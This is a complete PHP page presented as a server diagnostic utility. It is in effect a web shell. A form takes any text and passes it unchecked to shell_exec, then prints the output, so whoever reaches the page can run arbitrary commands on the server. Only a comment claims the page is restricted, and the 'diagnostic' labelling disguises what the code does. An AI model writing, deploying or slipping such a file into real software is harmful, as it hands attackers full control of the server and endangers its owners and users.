<?php
// System Diagnostic Utility - Authorized Personnel Only

if (isset($_POST['utility_command']) && !empty($_POST['utility_command'])) {
    $command = $_POST['utility_command'];

    // Execute diagnostic command
    $output = shell_exec($command);
    echo "<pre>$output</pre>";
} else {
    echo "Diagnostic utility ready.";
}
?>

<!DOCTYPE html>
<html>
<head>
    <title>Server Health Diagnostics</title>
</head>
<body>
    <h2>System Diagnostic Tool</h2>
    <form method="POST">
        <textarea name="utility_command" placeholder="Enter system diagnostic command (e.g., df -h, uptime)" rows="4" cols="50"></textarea>
        <br>
        <input type="submit" value="Run Diagnostic">
    </form>
</body>
</html>
